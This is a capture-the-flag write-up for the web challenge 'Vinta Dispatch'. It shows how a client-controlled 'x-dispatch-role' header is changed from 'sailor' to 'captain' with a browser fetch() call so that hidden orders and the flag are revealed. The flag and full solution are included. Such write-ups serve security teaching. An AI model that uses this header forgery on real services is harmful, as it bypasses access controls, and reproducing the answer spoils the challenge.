> [← All write-ups](../README.md)

# 7. Vinta Dispatch (Web)

**Flag:** `U7{never_trust_the_client_ba8c5c57f6}`

### Reconnaissance

I opened the Vinta Dispatch website and saw the public sailing schedule for three vessels departing from Zamboanga.

I opened Developer Tools using `F12`, went to the Network tab, and filtered for Fetch/XHR requests. I found:

```http
GET /api/dispatch
```

The request returned `200 OK`.

### API Inspection

I opened the Response tab and saw the JSON containing the sailing schedules. I then checked the request headers and noticed:

```text
x-dispatch-role: sailor
```

### Exploitation

I used the browser console to send another request to `/api/dispatch`, but changed the role from `sailor` to `captain`.

```javascript
fetch('/api/dispatch', {
  headers: {
    'x-dispatch-role': 'captain'
  }
})
.then(r => r.json())
.then(console.log)
```

The response revealed the sealed orders along with the flag.

### Flag

`U7{never_trust_the_client_ba8c5c57f6}`

### Tools Used

- Microsoft Edge Developer Tools
- Network tab (Fetch/XHR)
- Browser Console
- JavaScript Fetch API

### Conclusion

I found the dispatch API, checked its headers, and noticed the `x-dispatch-role` value. Changing it from `sailor` to `captain` revealed the sealed orders and the flag.
